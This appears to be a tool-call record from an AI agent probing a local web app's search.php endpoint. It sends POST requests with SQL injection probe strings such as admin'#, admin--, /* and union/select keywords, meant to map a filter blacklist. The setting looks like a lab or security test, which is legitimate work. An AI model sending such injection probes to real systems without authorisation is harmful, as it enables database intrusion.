# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"f_space","params":{"form":{"username":"admin x"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试空白字符是否单独触发过滤","tool_name":"do_http_request"},{"identifier":"f_quote_hash","params":{"form":{"username":"admin'#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试单引号+注释符是否被过滤（关键：验证是否转义）","tool_name":"do_http_request"},{"identifier":"f_dashdash","params":{"form":{"username":"admin--"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试 -- 是否在黑名单","tool_name":"do_http_request"},{"identifier":"f_union","params":{"form":{"username":"adminunion"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试 union 关键字","tool_name":"do_http_request"},{"identifier":"f_select","params":{"form":{"username":"adminselect"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试 select 关键字","tool_name":"do_http_request"},{"identifier":"f_or_word","params":{"form":{"username":"adminOR1"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试大写 OR 无空格相邻文本","tool_name":"do_http_request"},{"identifier":"f_dquote_space","params":{"form":{"username":"admin\" x"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试双引号+空格组合","tool_name":"do_http_request"},{"identifier":"f_star","params":{"form":{"username":"admin/*"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试注释开头 /*","tool_name":"do_http_request"}],"identifier":"map_blacklist_rules"}
```

